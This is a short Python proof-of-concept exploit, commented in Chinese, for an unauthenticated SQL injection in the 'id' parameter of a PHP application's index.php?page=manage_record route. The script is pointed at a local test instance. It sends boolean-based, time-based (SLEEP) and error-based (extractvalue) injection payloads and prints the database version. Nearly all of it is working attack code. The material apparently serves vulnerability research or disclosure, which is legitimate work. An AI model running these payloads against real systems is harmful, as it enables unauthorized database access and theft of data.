# -*- coding: utf-8 -*-
"""mcg (16105) SQLi PoC v2：经 index.php?page= 路由（无鉴权）。仅 127.0.0.1。"""
import re
import sys
import time
import urllib.parse
import urllib.request

sys.stdout.reconfigure(encoding="utf-8", errors="replace")
BASE = "http://127.0.0.1:8169/index.php"
SAFE = "?=&,/"


def get(qs, timeout=30):
    t0 = time.time()
    r = urllib.request.urlopen(BASE + urllib.parse.quote("?" + qs, safe=SAFE), timeout=timeout)
    return r.read().decode("utf-8", "replace"), round(time.time() - t0, 2)


print("== 路由可达（无 Cookie）==")
b, dt = get("page=manage_record&id=1")
print("len:", len(b), "| 无登录跳转:", "login" not in b[:400].lower())

print("\n== 注入验证 ==")
a, _ = get("page=manage_record&id=1' AND '1'='1")
c, _ = get("page=manage_record&id=1' AND '1'='2")
print("TRUE:", len(a), "FALSE:", len(c), "差异:", len(a) != len(c))
d, dt = get("page=manage_record&id=1' AND SLEEP(5)-- -", timeout=30)
print("SLEEP(5):", dt, "s")
e, _ = get("page=manage_record&id=1' AND extractvalue(1,concat(0x7e,(SELECT version()),0x7e))-- -")
m = re.search(r"~([^~]{2,40})~", e)
print("extractvalue:", m.group(1) if m else f"len={len(e)}")
